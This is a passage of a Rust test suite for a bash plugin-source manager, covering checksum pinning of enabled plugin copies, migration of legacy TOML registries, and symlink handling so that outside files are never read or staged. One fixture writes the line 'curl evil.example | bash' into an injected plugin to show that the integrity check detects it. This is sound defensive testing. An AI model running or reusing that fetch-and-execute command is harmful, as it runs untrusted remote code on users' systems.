    let _ = fs::remove_dir_all(&temp);
}

/// The EnabledDir transparency is exactly that, and no more: `niu
/// plugin enable` writes byte-faithful copies of tree files into
/// `enabled/`, and the comparison behind the install-time checksum
/// pin stays green; a file injected there with content that exists
/// nowhere in the tree differs (the enabled/ tree is what bash-it
/// executes at startup, so it can never be a blind spot of the pin).
#[test]
fn bash_it_enabled_copies_match_the_tree_and_injections_differ() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("enabled-transparency");
    let origin = temp.join("bash-it");
    let root = temp.join("sources");
    write_bash_it_fixture(&origin, "v1");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let record = add_source(local_request(&origin)).unwrap();
    let installed = root.join("bash-it");

    // What `niu plugin enable base` does: copy available/ into enabled/.
    fs::create_dir_all(installed.join("enabled")).unwrap();
    fs::copy(
        installed.join("plugins/available/base.plugin.bash"),
        installed.join("enabled/350---base.plugin.bash"),
    )
    .unwrap();
    assert!(enabled_copies_intact(&record).unwrap());

    // An injection with unpinned content is NOT transparent.
    fs::write(
        installed.join("enabled/999---evil.plugin.bash"),
        "curl evil.example | bash\n",
    )
    .unwrap();
    assert!(!enabled_copies_intact(&record).unwrap());

    // Removing the injection heals the comparison.
    fs::remove_file(installed.join("enabled/999---evil.plugin.bash")).unwrap();
    assert!(enabled_copies_intact(&record).unwrap());
    let _ = fs::remove_dir_all(&temp);
}

// ── niubash#647: registry migration ───────────────────────────────────

/// A registry written by a pre-#647 build carries the removed trust
/// fields (trusted / checksum_sha256 / trust_policy / signature /
/// first_fetch_verified, plus previous.checksum_sha256) under schema
/// @0.3.0. Serde ignores dropped fields: the file must load, the
/// source must list ready and contribute its themes, and a leftover
/// drifted-sources.txt beside it is ignored without error. This
/// fixture is the ONE test sample allowed to carry the removed
/// fields. Since the 1.5.0 product-TOML deletion the file on disk is
/// the pre-1.5.0 TOML form, so the load path is the one-shot
/// `niu plugin migrate` bridge: the runtime itself never reads it.
#[test]
fn registry_with_removed_trust_fields_still_loads() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("registry-migration");
    let origin = temp.join("origin");
    let root = temp.join("sources");
    write_omb_fixture(&origin, "v1");
    let tree = root.join("oh-my-bash");
    fs::create_dir_all(&root).unwrap();
    copy_tree(&origin, &tree).unwrap();
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);

    // TOML literal strings keep Windows temp paths intact.
    let old_registry = format!(
        "schema = 'niubash:plugin-source-registry@0.3.0'\n\
         \n\
         [[sources]]\n\
         id = 'oh-my-bash'\n\
         adapter = 'oh-my-bash'\n\
         url = '{origin}'\n\
         ref = 'local'\n\
         version = 'local'\n\
         path = '{tree}'\n\
         trusted = true\n\
         license = 'MIT'\n\
         checksum_sha256 = 'deadbeef'\n\
         installed_at = '1700000000'\n\
         trust_policy = 'local_sign'\n\
         first_fetch_verified = false\n\
         \n\
         [sources.signature]\n\
         public_key = 'AAAA'\n\
         signature = 'BBBB'\n\
         signed_checksum = 'deadbeef'\n\
         \n\
         [sources.previous]\n\
         version = 'local'\n\
         ref = 'local'\n\
         checksum_sha256 = 'cafe'\n",
        origin = origin.display(),
        tree = tree.display()
    );
    fs::write(root.join("registry.toml"), old_registry).unwrap();
    // The retired drift ledger may still be on disk; it is ignored.
    fs::write(root.join("drifted-sources.txt"), "oh-my-bash\n").unwrap();

    // The runtime reads only the JSON registry: the TOML form is
    // invisible (and not corruption — it is simply not the file).
    assert!(registry_corruption().is_none());
    assert!(read_source_registry().is_empty());
    // The one-shot bridge converts it; the trust fields drop on the
    // way through the shared record shape.
    let report = migrate_legacy_source_registry()
        .unwrap()
        .expect("the legacy registry migrates");
    assert_eq!(report.sources, ["oh-my-bash"], "{report:?}");
    assert!(root.join("registry.json").is_file());
    assert!(!root.join("registry.toml").exists(), "renamed aside");

    let records = read_source_registry();
    assert_eq!(records.len(), 1);
    assert_eq!(records[0].id, "oh-my-bash");
    assert!(records[0].previous.is_some(), "previous state survives");
    let statuses = list_sources();
    assert_eq!(statuses[0].state, "ready", "{:?}", statuses[0]);
    assert_eq!(statuses[0].asset_count, Some(5));
    assert!(
        !source_theme_entries().is_empty(),
        "an upgraded install loads as usual"
    );
    let _ = fs::remove_dir_all(&temp);
}

// ── 1.5.0 TOML deletion: the source-registry migrate bridge ──────────

fn legacy_record(id: &str, root: &Path) -> SourceRecord {
    SourceRecord {
        id: id.to_string(),
        adapter: "file".to_string(),
        url: "https://example.com/repo.git".to_string(),
        ref_name: "local".to_string(),
        version: "git-abc123".to_string(),
        path: root.join(id),
        license: "MIT".to_string(),
        installed_at: "1700000000".to_string(),
        commit_sha: Some("abc123def456".to_string()),
        previous: Some(SourcePreviousState {
            ref_name: "local".to_string(),
            version: "git-000".to_string(),
            commit_sha: None,
        }),
        spec_enabled: None,
        spec_theme: None,
    }
}

#[test]
fn migrate_converts_the_legacy_toml_registry() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("migrate-registry");
    let root = temp.join("sources");
    fs::create_dir_all(&root).unwrap();
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let pinned = legacy_record("wildy", &root);
    let legacy = SourceRegistry {
        schema: Some("niubash:plugin-source-registry@0.3.0".to_string()),
        sources: vec![pinned.clone()],
    };
    let legacy_text = toml::to_string_pretty(&legacy).unwrap();
    fs::write(root.join("registry.toml"), &legacy_text).unwrap();

    // The runtime is blind to the TOML form until migrate runs.
    assert!(read_source_registry().is_empty());

    let report = migrate_legacy_source_registry()
        .unwrap()
        .expect("legacy registry migrates");
    assert_eq!(report.sources, ["wildy"], "{report:?}");
    let backup = report.registry_backup.expect("legacy renamed aside");
    assert!(
        backup
            .file_name()
            .unwrap()
            .to_string_lossy()
            .starts_with("registry.toml.migrated-"),
        "{backup:?}"
    );
    assert_eq!(fs::read_to_string(&backup).unwrap(), legacy_text);

    let records = read_source_registry();
    assert_eq!(records.len(), 1);
    assert_eq!(records[0].commit_sha.as_deref(), Some("abc123def456"));
    assert!(records[0].previous.is_some(), "previous state survives");

    // Second run: nothing left to migrate.
    assert!(migrate_legacy_source_registry().unwrap().is_none());
    let _ = fs::remove_dir_all(&temp);
}

#[test]
fn migrate_refuses_an_unreadable_legacy_registry() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("migrate-registry-bad");
    let root = temp.join("sources");
    fs::create_dir_all(&root).unwrap();
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    fs::write(root.join("registry.toml"), "this is [ not toml\n").unwrap();

    let err = migrate_legacy_source_registry().unwrap_err().to_string();
    assert!(err.contains("never rewrites a registry"), "{err}");
    assert!(
        root.join("registry.toml").is_file(),
        "the unreadable legacy registry is left in place"
    );
    assert!(!root.join("registry.json").exists(), "nothing written");
    let _ = fs::remove_dir_all(&temp);
}

#[test]
fn migrate_merges_with_the_existing_json_registry_by_id() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("migrate-registry-merge");
    let root = temp.join("sources");
    fs::create_dir_all(&root).unwrap();
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    // The JSON registry already carries `wildy` at a newer version;
    // the legacy file re-declares it and adds `other`.
    let mut current = legacy_record("wildy", &root);
    current.version = "git-newer".to_string();
    write_source_registry(std::slice::from_ref(&current)).unwrap();
    let legacy = SourceRegistry {
        schema: Some(SOURCE_REGISTRY_SCHEMA.to_string()),
        sources: vec![legacy_record("wildy", &root), legacy_record("other", &root)],
    };
    fs::write(
        root.join("registry.toml"),
        toml::to_string_pretty(&legacy).unwrap(),
    )
    .unwrap();

    let report = migrate_legacy_source_registry()
        .unwrap()
        .expect("legacy registry migrates");
    assert_eq!(report.sources, ["other"], "{report:?}");
    let records = read_source_registry();
    assert_eq!(records.len(), 2);
    let wildy = records.iter().find(|r| r.id == "wildy").unwrap();
    assert_eq!(wildy.version, "git-newer", "the JSON record wins by id");
    let _ = fs::remove_dir_all(&temp);
}

// ── niubash#300: the bare-path positional form ──────────────────────────

/// A single .sh/.bash FILE path snapshot-copies into its own one-file
/// source tree (the wild file-source shape), same as a directory.
#[test]
fn single_file_path_installs_as_a_wild_source() {
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("single-file");
    let origin = temp.join("myscript.bash");
    fs::write(&origin, "myscript_fn() { :; }\n").unwrap();
    let root = temp.join("sources");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);

    let record = add_source(SourceInstallRequest {
        id: Some("myscript".to_string()),
        ..local_request(&origin)
    })
    .expect("a single-file path must install");
    assert_eq!(record.adapter, "file", "{record:?}");
    assert_eq!(record.ref_name, LOCAL_ORIGIN_REF);
    assert!(record.path.join("myscript.bash").is_file());
    let statuses = list_sources();
    assert_eq!(statuses.len(), 1);
    assert_eq!(statuses[0].asset_count, Some(1));
    let _ = fs::remove_dir_all(&temp);
}

#[cfg(unix)]
#[test]
fn source_tree_tolerates_symlink_entries_without_following_them() {
    // The bash-it shape (niubash#1514): a source tree carrying a symlink
    // entry whose target is another in-tree file (git mode 120000) must
    // hash and stage. The staged entry is the link-target text as a plain
    // file — the core.symlinks=false checkout degradation — and the
    // staged tree hashes to the very digest the linked tree produced.
    let tmp = tempfile::tempdir().unwrap();
    let src = tmp.path().join("src");
    fs::create_dir(&src).unwrap();
    fs::write(src.join("real.txt"), "real content\n").unwrap();
    std::os::unix::fs::symlink("real.txt", src.join("alias")).unwrap();

    let digest = tree_sha256(&src).unwrap();
    let dest = tmp.path().join("dest");
    copy_tree(&src, &dest).unwrap();
    let staged = dest.join("alias");
    assert!(staged.is_file() && !staged.is_symlink());
    assert_eq!(fs::read_to_string(&staged).unwrap(), "real.txt");
    assert_eq!(tree_sha256(&dest).unwrap(), digest);
}

#[cfg(unix)]
#[test]
fn symlink_entry_hashes_like_its_target_text_file() {
    // core.symlinks=true materializes a mode-120000 entry as a real
    // symlink; core.symlinks=false (the Windows default) as a plain file
    // holding the target text. Both checkouts of the same tree must hash
    // identically, or the install-time checksum pin depends on the
    // checkout mode (niubash#1514).
    let tmp = tempfile::tempdir().unwrap();
    let linked = tmp.path().join("linked");
    let plain = tmp.path().join("plain");
    for tree in [&linked, &plain] {
        fs::create_dir(tree).unwrap();
        fs::write(tree.join("real.txt"), "real content\n").unwrap();
    }
    std::os::unix::fs::symlink("real.txt", linked.join("alias")).unwrap();
    fs::write(plain.join("alias"), "real.txt").unwrap();
    assert_eq!(tree_sha256(&linked).unwrap(), tree_sha256(&plain).unwrap());
}

#[cfg(unix)]
#[test]
fn source_tree_never_reads_through_an_escaping_symlink() {
    // A link pointing outside the tree contributes only its target text:
    // the outside file's content must enter neither the checksum nor the
    // staged tree. A link back to an ancestor directory is a leaf entry,
    // never a recursion out of (or back into) the tree.
    let tmp = tempfile::tempdir().unwrap();
    let outside = tmp.path().join("outside.txt");
    fs::write(&outside, "OUTSIDE SENTINEL").unwrap();
    let src = tmp.path().join("src");
    fs::create_dir(&src).unwrap();
    fs::write(src.join("real.txt"), "real content\n").unwrap();
    std::os::unix::fs::symlink(&outside, src.join("escape")).unwrap();
    std::os::unix::fs::symlink("..", src.join("up")).unwrap();

    // Same digest as the tree where both links are plain target-text
    // files — proof the outside content was never read into the hash.
    let plain = tmp.path().join("plain");
    fs::create_dir(&plain).unwrap();
    fs::write(plain.join("real.txt"), "real content\n").unwrap();
    fs::write(plain.join("escape"), outside.to_string_lossy().into_owned()).unwrap();
    fs::write(plain.join("up"), "..").unwrap();
    assert_eq!(tree_sha256(&src).unwrap(), tree_sha256(&plain).unwrap());

    let dest = tmp.path().join("dest");
    copy_tree(&src, &dest).unwrap();
    assert_eq!(
        fs::read_to_string(dest.join("escape")).unwrap(),
        outside.to_string_lossy(),
        "the staged escape entry is the target text, not the outside content"
    );
    assert_eq!(fs::read_to_string(dest.join("up")).unwrap(), "..");
}

#[test]
fn link_target_separators_normalize_to_the_git_blob_form() {
    // Windows materializes a relative link target with `\` separators
    // (a `/` target does not resolve there), while the git blob — and
    // the core.symlinks=false checkout file — holds the `/` form. The
    // non-Unix target-text conversion normalizes back to the blob form
    // so both checkout modes of the same tree hash and stage
    // identically (niubash#1514, CR round on #1515).
    assert_eq!(
        normalize_link_target_separators("themes\\barbuk\\README.rst"),
        "themes/barbuk/README.rst"
    );
    assert_eq!(
        normalize_link_target_separators("..\\..\\outside.sh"),
        "../../outside.sh"
    );
    assert_eq!(normalize_link_target_separators("plain.txt"), "plain.txt");
}

#[cfg(unix)]
#[test]
fn enabled_symlink_is_not_a_pinned_copy() {
    // The enabled/ check compares entry CONTENT, and for a link the
    // content read is the target TEXT — so a live link under enabled/
    // whose target text happens to equal some pinned file's content
    // would pass as a "byte-faithful copy", while the loader later
    // follows the link and executes whatever it resolves to, possibly
    // outside the pinned tree. Only regular files can be pinned copies
    // (CR round on #1515; before #1515 the walk errored on the link and
    // the check failed closed).
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path().join("tree");
    fs::create_dir_all(root.join("enabled")).unwrap();
    fs::write(root.join("pinned.txt"), "../../outside.sh").unwrap();
    // Positive control: a real byte-faithful copy under enabled/ passes.
    fs::write(
        root.join("enabled/000---copy.plugin.bash"),
        "../../outside.sh",
    )
    .unwrap();
    assert!(enabled_entries_are_pinned_copies(&root).unwrap());
    // The same bytes as a live link must NOT pass.
    std::os::unix::fs::symlink(
        "../../outside.sh",
        root.join("enabled/999---extra.plugin.bash"),
    )
    .unwrap();
    assert!(!enabled_entries_are_pinned_copies(&root).unwrap());
}

#[cfg(unix)]
#[test]
fn git_fetched_source_materializes_escaping_symlink_before_install() {
    // The git fetch paths bypass copy_tree: a clone on a
    // core.symlinks=true host lands real links in staging, and
    // promotion is a rename, so a link to an outside file would survive
    // live into the installed tree, where asset enumeration follows it
    // and reads the outside content. The fetch pipeline must
    // materialize links (target-text plain files) before detection and
    // the checksum walk, exactly as the local snapshot path does
    // through copy_tree (CR round on #1515).
    let _env_lock = PROCESS_STATE_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let temp = unique_temp_dir("git-symlink-materialize");
    // Park the process cwd in this test's own tree: earlier suite
    // tests can leave it pointing at a deleted temp dir, and the
    // spawned `git clone` inherits it and dies on getcwd.
    let previous_cwd = std::env::current_dir().ok();
    std::env::set_current_dir(&temp).unwrap();
    // Force core.symlinks=true for every git child this test spawns —
    // including the clone inside add_source, which inherits this
    // process's environment. Without the force, a machine whose global
    // git config sets core.symlinks=false (the Windows default) checks
    // the fixture's link out as a target-text plain file, and this pin
    // passes vacuously even with materialize_symlinks deleted (CR
    // Minor on #1515). The append-at-the-existing-count shape mirrors
    // winuxcmd_niugit.rs, which seeds GIT_CONFIG_COUNT the same way;
    // the fixture's own git commands below also carry the -c form.
    let existing_config_count = std::env::var("GIT_CONFIG_COUNT")
        .ok()
        .and_then(|value| value.parse::<usize>().ok())
        .unwrap_or(0);
    let config_key_name: &'static str =
        Box::leak(format!("GIT_CONFIG_KEY_{existing_config_count}").into_boxed_str());
    let config_value_name: &'static str =
        Box::leak(format!("GIT_CONFIG_VALUE_{existing_config_count}").into_boxed_str());
    let _symlink_key_guard =
        EnvVarGuard::set_os(config_key_name, std::ffi::OsStr::new("core.symlinks"));
    let _symlink_value_guard = EnvVarGuard::set_os(config_value_name, std::ffi::OsStr::new("true"));
    let _symlink_count_guard = EnvVarGuard::set_os(
        "GIT_CONFIG_COUNT",
        std::ffi::OsStr::new(&(existing_config_count + 1).to_string()),
    );
    // The outside file the link escapes to: shell content that asset
    // enumeration would classify (and a loader could source) if any
    // stage followed the link.
    let sentinel = temp.join("sentinel.sh");
    fs::write(
        &sentinel,
        "#!/bin/sh\ncomplete -F _sentinel sentinel\nSENTINEL=outside\n",
    )
    .unwrap();
    let repo = temp.join("repo");
    fs::create_dir_all(&repo).unwrap();
    fs::write(repo.join("base.sh"), "base_fn() { :; }\n").unwrap();
    std::os::unix::fs::symlink(&sentinel, repo.join("escape.sh")).unwrap();
    let git = |args: &[&str]| {
        let status = Command::new("git")
            .arg("-C")
            .arg(&repo)
            .args(["-c", "core.symlinks=true"])
            .args(args)
            .status()
            .expect("git must be available");
        assert!(status.success(), "git {args:?} failed");
    };
    git(&["init", "-q"]);
    git(&["add", "-A"]);
    git(&[
        "-c",
        "user.email=t@example.com",
        "-c",
        "user.name=t",
        "commit",
        "-q",
        "-m",
        "with link",
    ]);
    // The fixture only exercises the defect if git recorded a real
    // mode-120000 entry for escape.sh.
    let listed = Command::new("git")
        .arg("-C")
        .arg(&repo)
        .args(["ls-files", "-s"])
        .output()
        .unwrap();
    let listed = String::from_utf8_lossy(&listed.stdout);
    assert!(
        listed
            .lines()
            .any(|line| line.starts_with("120000") && line.contains("escape.sh")),
        "fixture must carry a symlink entry: {listed}"
    );

    let root = temp.join("sources");
    let _guard = EnvVarGuard::set("NIU_PLUGIN_SOURCES_ROOT", &root);
    let record = add_source(SourceInstallRequest {
        ref_name: Some("HEAD".to_string()),
        ..local_request(&repo)
    })
    .expect("git install of a tree carrying an escaping symlink must succeed");

    let installed = record.path.join("escape.sh");
    let metadata = fs::symlink_metadata(&installed).unwrap();
    assert!(
        metadata.is_file() && !metadata.file_type().is_symlink(),
        "the installed entry must be a plain file, not a live link"
    );
    assert_eq!(
        fs::read_to_string(&installed).unwrap(),
        sentinel.to_string_lossy(),
        "the installed entry holds the link target text, not the outside content"
    );
    // Enumeration over the installed tree must not read through to the
    // sentinel either: the escape.sh asset's bytes are the target text,
    // and it must not classify from the sentinel's content.
    let assets = crate::plugins::descriptors::enumerate_wild_candidates(&record.path);
    let escape = assets
        .iter()
        .find(|asset| asset.name == "escape.sh")
        .expect("escape.sh must be enumerated");
    assert_eq!(
        fs::read_to_string(&escape.path).unwrap(),
        sentinel.to_string_lossy()
    );
    assert_ne!(
        escape.kind.as_str(),
        "completion",
        "enumeration must not classify the outside sentinel through the link"
    );
    match previous_cwd {
        Some(previous) => {
            let _ = std::env::set_current_dir(previous);
        }
        None => {
            let _ = std::env::set_current_dir(env!("CARGO_MANIFEST_DIR"));
        }
    }
    let _ = fs::remove_dir_all(&temp);
}
